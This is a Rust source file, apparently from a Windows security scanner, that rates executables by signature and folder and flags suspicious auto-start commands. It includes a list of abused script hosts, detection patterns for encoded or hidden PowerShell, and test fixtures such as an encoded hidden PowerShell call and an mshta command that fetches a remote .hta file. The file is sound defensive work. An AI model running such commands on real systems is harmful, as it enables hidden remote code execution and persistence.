//! Pure assessment rules for executables and auto-start commands.
//!
//! Nothing here touches the operating system: callers supply paths,
//! signature results, and known folder locations. That keeps every rule
//! deterministic and unit-testable.
//!
//! Verdicts produced here are at most [`Verdict::Suspicious`]; heuristics can
//! never confirm a threat (ADR 0006).

use crate::system::{Assessment, LocationKind, SignatureInfo, SignatureStatus};
use crate::{Confidence, Evidence, Verdict};

/// Well-known folders used to classify where a file lives.
#[derive(Debug, Clone, Default)]
pub struct KnownLocations {
    pub windows_dir: Option<String>,
    pub program_files: Vec<String>,
    /// Folders a standard user can write to.
    pub user_writable: Vec<String>,
}

fn normalize(path: &str) -> String {
    let mut p = path
        .trim()
        .trim_matches('"')
        .replace('/', "\\")
        .to_lowercase();
    // Strip NT object-manager and Win32 long-path prefixes.
    for prefix in [r"\??\", r"\\?\"] {
        if let Some(rest) = p.strip_prefix(prefix) {
            p = rest.to_string();
        }
    }
    p
}

fn is_under(path: &str, dir: &str) -> bool {
    let dir = normalize(dir);
    let dir = dir.trim_end_matches('\\');
    !dir.is_empty()
        && path.len() > dir.len()
        && path.starts_with(dir)
        && path.as_bytes()[dir.len()] == b'\\'
}

impl KnownLocations {
    /// Classifies a file path. More specific folders win: a user-writable
    /// folder nested inside another category is reported as user-writable.
    pub fn classify(&self, path: &str) -> LocationKind {
        let p = normalize(path);
        if p.is_empty() {
            return LocationKind::Unknown;
        }
        if self.user_writable.iter().any(|d| is_under(&p, d)) {
            return LocationKind::UserWritable;
        }
        if self.program_files.iter().any(|d| is_under(&p, d)) {
            return LocationKind::ProgramFiles;
        }
        if self.windows_dir.as_deref().is_some_and(|d| is_under(&p, d)) {
            return LocationKind::System;
        }
        LocationKind::Other
    }

    /// Resolves NT-style image paths used by services and drivers, such as
    /// `\SystemRoot\System32\foo.sys` or `System32\drivers\bar.sys`.
    pub fn resolve_image_path(&self, path: &str) -> String {
        let trimmed = path.trim();
        let lower = trimmed.to_lowercase();
        if let Some(win) = &self.windows_dir {
            if let Some(rest) = lower
                .strip_prefix(r"\systemroot\")
                .map(|_| &trimmed[r"\SystemRoot\".len()..])
            {
                return format!(r"{}\{rest}", win.trim_end_matches('\\'));
            }
            if lower.starts_with(r"system32\") || lower.starts_with(r"syswow64\") {
                return format!(r"{}\{trimmed}", win.trim_end_matches('\\'));
            }
        }
        trimmed.strip_prefix(r"\??\").unwrap_or(trimmed).to_string()
    }
}

/// Extracts the executable path from a command line.
///
/// Handles quoted paths and unquoted paths containing spaces (the classic
/// `C:\Program Files\App\app.exe --flag` ambiguity) by testing successively
/// longer prefixes with `exists`.
pub fn executable_from_command(command: &str, exists: impl Fn(&str) -> bool) -> Option<String> {
    let cmd = command.trim();
    if cmd.is_empty() {
        return None;
    }
    if let Some(rest) = cmd.strip_prefix('"') {
        return rest
            .split('"')
            .next()
            .map(str::to_string)
            .filter(|s| !s.is_empty());
    }

    let tokens: Vec<&str> = cmd.split(' ').collect();
    for end in 1..=tokens.len() {
        let candidate = tokens[..end].join(" ");
        if exists(&candidate) {
            return Some(candidate);
        }
        let with_ext = format!("{candidate}.exe");
        if exists(&with_ext) {
            return Some(with_ext);
        }
    }
    tokens.first().map(|s| (*s).to_string())
}

fn location_label(kind: LocationKind) -> &'static str {
    match kind {
        LocationKind::System => "the Windows folder",
        LocationKind::ProgramFiles => "Program Files",
        LocationKind::UserWritable => "a folder any user can write to",
        LocationKind::Other => "a non-standard folder",
        LocationKind::Unknown => "an unknown location",
    }
}

/// Assesses an executable from its signature and location.
pub fn assess_executable(signature: &SignatureInfo, location: LocationKind) -> Assessment {
    match signature.status {
        SignatureStatus::Valid => Assessment {
            verdict: Verdict::Clean,
            confidence: Confidence::High,
            reasons: vec![Evidence::new(
                "Valid signature",
                format!(
                    "Digitally signed by {}.",
                    signature.signer.as_deref().unwrap_or("a trusted publisher")
                ),
            )],
        },
        SignatureStatus::Invalid => Assessment {
            verdict: Verdict::Suspicious,
            confidence: Confidence::Medium,
            reasons: vec![Evidence::new(
                "Invalid signature",
                "The file carries a signature that Windows does not trust. It may have been \
                 modified after signing, or the certificate is untrusted, revoked, or expired.",
            )],
        },
        SignatureStatus::Unsigned if location == LocationKind::UserWritable => Assessment {
            verdict: Verdict::Suspicious,
            confidence: Confidence::Low,
            reasons: vec![
                Evidence::new("Not signed", "The file has no digital signature."),
                Evidence::new(
                    "User-writable location",
                    "It runs from a folder any program can write to without administrator \
                     rights. Many legitimate tools do this too, but it is a common pattern \
                     for malware, so it is worth a look.",
                ),
            ],
        },
        SignatureStatus::Unsigned => Assessment {
            verdict: Verdict::Unknown,
            confidence: Confidence::Low,
            reasons: vec![Evidence::new(
                "Not signed",
                format!(
                    "The file has no digital signature and is located in {}. Many legitimate \
                     programs are unsigned.",
                    location_label(location)
                ),
            )],
        },
        SignatureStatus::Unavailable => Assessment {
            verdict: Verdict::Unknown,
            confidence: Confidence::Low,
            reasons: vec![Evidence::new(
                "Not inspected",
                "Tevriq could not read this file. Protected system processes and other \
                 users' programs may require administrator rights.",
            )],
        },
    }
}

/// Script hosts and "living off the land" binaries commonly abused to run
/// malicious code from auto-start locations.
const SCRIPT_HOSTS: &[&str] = &[
    "powershell.exe",
    "pwsh.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "rundll32.exe",
    "regsvr32.exe",
    "cmd.exe",
];

/// Inspects an auto-start command line for patterns typical of persistence
/// malware. Returns additional reasons, each of which marks the item as
/// suspicious.
pub fn command_line_red_flags(command: &str, locations: &KnownLocations) -> Vec<Evidence> {
    let lower = command.to_lowercase();
    let mut flags = Vec::new();

    let host = SCRIPT_HOSTS.iter().find(|h| {
        lower.contains(&format!("\\{h}"))
            || lower.starts_with(*h)
            || lower.starts_with(&format!("\"{h}"))
    });

    if let Some(host) = host {
        let ps = host.starts_with("powershell") || host.starts_with("pwsh");
        if ps
            && ["-enc", "-encodedcommand", "-e "]
                .iter()
                .any(|f| lower.contains(f))
        {
            flags.push(Evidence::new(
                "Encoded PowerShell",
                "Runs PowerShell with an encoded command, which hides what it does. This is \
                 rarely needed by legitimate software.",
            ));
        }
        if ps && (lower.contains("-w hidden") || lower.contains("-windowstyle hidden")) {
            flags.push(Evidence::new(
                "Hidden PowerShell window",
                "Starts PowerShell with its window hidden.",
            ));
        }
        if ["http://", "https://", "ftp://"]
            .iter()
            .any(|s| lower.contains(s))
        {
            flags.push(Evidence::new(
                "Downloads from the internet",
                format!("Uses {host} with a web address, which can fetch and run remote code."),
            ));
        }
        if host == &"mshta.exe" {
            flags.push(Evidence::new(
                "HTML application host",
                "Runs mshta.exe, a legacy component frequently abused by malware.",
            ));
        }
        let args_in_user_dir = lower
            .split(['"', ' ', ','])
            .any(|token| locations.classify(token) == LocationKind::UserWritable);
        if args_in_user_dir {
            flags.push(Evidence::new(
                "Script host runs a user-writable file",
                format!("Uses {host} to run a file stored in a folder any program can write to."),
            ));
        }
    }
    flags
}

/// Combines an executable assessment with command-line red flags. Any red
/// flag raises the verdict to suspicious.
pub fn assess_startup(
    signature: &SignatureInfo,
    location: LocationKind,
    file_exists: bool,
    command: &str,
    locations: &KnownLocations,
) -> Assessment {
    let flags = command_line_red_flags(command, locations);
    let mut assessment = if file_exists {
        assess_executable(signature, location)
    } else {
        Assessment {
            verdict: Verdict::Unknown,
            confidence: Confidence::Low,
            reasons: vec![Evidence::new(
                "Target not found",
                "The program this entry points to does not exist. It is probably left over \
                 from an uninstalled application.",
            )],
        }
    };

    if !flags.is_empty() {
        // A trusted signer on the host (e.g. Microsoft-signed powershell.exe)
        // says nothing about the script it is told to run.
        assessment.reasons.retain(|r| r.label != "Valid signature");
        assessment.verdict = assessment.verdict.max(Verdict::Suspicious);
        assessment.confidence = Confidence::Medium;
        assessment.reasons.extend(flags);
    }
    assessment
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::system::SignatureKind;

    fn locations() -> KnownLocations {
        KnownLocations {
            windows_dir: Some(r"C:\Windows".into()),
            program_files: vec![r"C:\Program Files".into(), r"C:\Program Files (x86)".into()],
            user_writable: vec![
                r"C:\Users\alex\AppData".into(),
                r"C:\Users\alex\Downloads".into(),
                r"C:\Windows\Temp".into(),
            ],
        }
    }

    fn valid() -> SignatureInfo {
        SignatureInfo {
            status: SignatureStatus::Valid,
            signer: Some("Microsoft Windows".into()),
            kind: Some(SignatureKind::Catalog),
        }
    }

    #[test]
    fn classifies_locations() {
        let l = locations();
        assert_eq!(
            l.classify(r"C:\Windows\System32\svchost.exe"),
            LocationKind::System
        );
        assert_eq!(
            l.classify(r"c:\program files\app\a.exe"),
            LocationKind::ProgramFiles
        );
        assert_eq!(
            l.classify(r"C:\Users\alex\AppData\Local\Temp\x.exe"),
            LocationKind::UserWritable
        );
        assert_eq!(l.classify(r"D:\Tools\x.exe"), LocationKind::Other);
        assert_eq!(l.classify(""), LocationKind::Unknown);
    }

    #[test]
    fn nested_user_writable_folder_wins() {
        assert_eq!(
            locations().classify(r"C:\Windows\Temp\dropper.exe"),
            LocationKind::UserWritable
        );
    }

    #[test]
    fn prefix_match_respects_folder_boundaries() {
        // "C:\Windows2" is not inside "C:\Windows".
        assert_eq!(
            locations().classify(r"C:\Windows2\a.exe"),
            LocationKind::Other
        );
    }

    #[test]
    fn strips_nt_prefixes() {
        assert_eq!(
            locations().classify(r"\??\C:\Windows\x.sys"),
            LocationKind::System
        );
    }

    #[test]
    fn resolves_service_image_paths() {
        let l = locations();
        assert_eq!(
            l.resolve_image_path(r"\SystemRoot\System32\drivers\x.sys"),
            r"C:\Windows\System32\drivers\x.sys"
        );
        assert_eq!(
            l.resolve_image_path(r"System32\drivers\y.sys"),
            r"C:\Windows\System32\drivers\y.sys"
        );
        assert_eq!(l.resolve_image_path(r"\??\C:\a.exe"), r"C:\a.exe");
    }

    #[test]
    fn parses_quoted_command() {
        let exe = executable_from_command(r#""C:\Program Files\App\app.exe" --min"#, |_| false);
        assert_eq!(exe.as_deref(), Some(r"C:\Program Files\App\app.exe"));
    }

    #[test]
    fn parses_unquoted_command_with_spaces() {
        let exists = |p: &str| p == r"C:\Program Files\App\app.exe";
        let exe = executable_from_command(r"C:\Program Files\App\app.exe /background", exists);
        assert_eq!(exe.as_deref(), Some(r"C:\Program Files\App\app.exe"));
    }

    #[test]
    fn appends_exe_extension_when_missing() {
        let exists = |p: &str| p == r"C:\Tools\agent.exe";
        let exe = executable_from_command(r"C:\Tools\agent -run", exists);
        assert_eq!(exe.as_deref(), Some(r"C:\Tools\agent.exe"));
    }

    #[test]
    fn falls_back_to_first_token() {
        assert_eq!(
            executable_from_command("notfound.exe -x", |_| false).as_deref(),
            Some("notfound.exe")
        );
        assert_eq!(executable_from_command("   ", |_| true), None);
    }

    #[test]
    fn signed_executable_is_clean() {
        let a = assess_executable(&valid(), LocationKind::UserWritable);
        assert_eq!(a.verdict, Verdict::Clean);
        assert!(a.reasons[0].detail.contains("Microsoft Windows"));
    }

    #[test]
    fn unsigned_in_user_folder_is_suspicious_not_malicious() {
        let a = assess_executable(&SignatureInfo::unsigned(), LocationKind::UserWritable);
        assert_eq!(a.verdict, Verdict::Suspicious);
        assert_eq!(a.confidence, Confidence::Low);
    }

    #[test]
    fn unsigned_in_program_files_is_unknown() {
        let a = assess_executable(&SignatureInfo::unsigned(), LocationKind::ProgramFiles);
        assert_eq!(a.verdict, Verdict::Unknown);
    }

    #[test]
    fn invalid_signature_is_suspicious() {
        let sig = SignatureInfo {
            status: SignatureStatus::Invalid,
            signer: None,
            kind: Some(SignatureKind::Embedded),
        };
        assert_eq!(
            assess_executable(&sig, LocationKind::ProgramFiles).verdict,
            Verdict::Suspicious
        );
    }

    #[test]
    fn flags_encoded_hidden_powershell() {
        let cmd =
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden -enc SQBFAFgA";
        let flags = command_line_red_flags(cmd, &locations());
        let labels: Vec<_> = flags.iter().map(|f| f.label.as_str()).collect();
        assert!(labels.contains(&"Encoded PowerShell"));
        assert!(labels.contains(&"Hidden PowerShell window"));
    }

    #[test]
    fn flags_script_host_running_user_writable_file() {
        let cmd = r#"wscript.exe "C:\Users\alex\AppData\Roaming\upd.vbs""#;
        let flags = command_line_red_flags(cmd, &locations());
        assert!(
            flags
                .iter()
                .any(|f| f.label == "Script host runs a user-writable file")
        );
    }

    #[test]
    fn flags_mshta_with_url() {
        let flags = command_line_red_flags("mshta.exe https://example.invalid/a.hta", &locations());
        assert!(flags.len() >= 2);
    }

    #[test]
    fn ordinary_command_has_no_flags() {
        let cmd = r#""C:\Program Files\Vendor\tray.exe" --autostart"#;
        assert_eq!(command_line_red_flags(cmd, &locations()).len(), 0);
    }

    #[test]
    fn red_flags_override_trusted_host_signature() {
        let cmd = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -enc AAAA";
        let a = assess_startup(&valid(), LocationKind::System, true, cmd, &locations());
        assert_eq!(a.verdict, Verdict::Suspicious);
        assert!(a.reasons.iter().all(|r| r.label != "Valid signature"));
    }

    #[test]
    fn missing_target_is_unknown() {
        let a = assess_startup(
            &SignatureInfo::unavailable(),
            LocationKind::ProgramFiles,
            false,
            r#""C:\Program Files\Gone\gone.exe""#,
            &locations(),
        );
        assert_eq!(a.verdict, Verdict::Unknown);
        assert_eq!(a.reasons[0].label, "Target not found");
    }
}
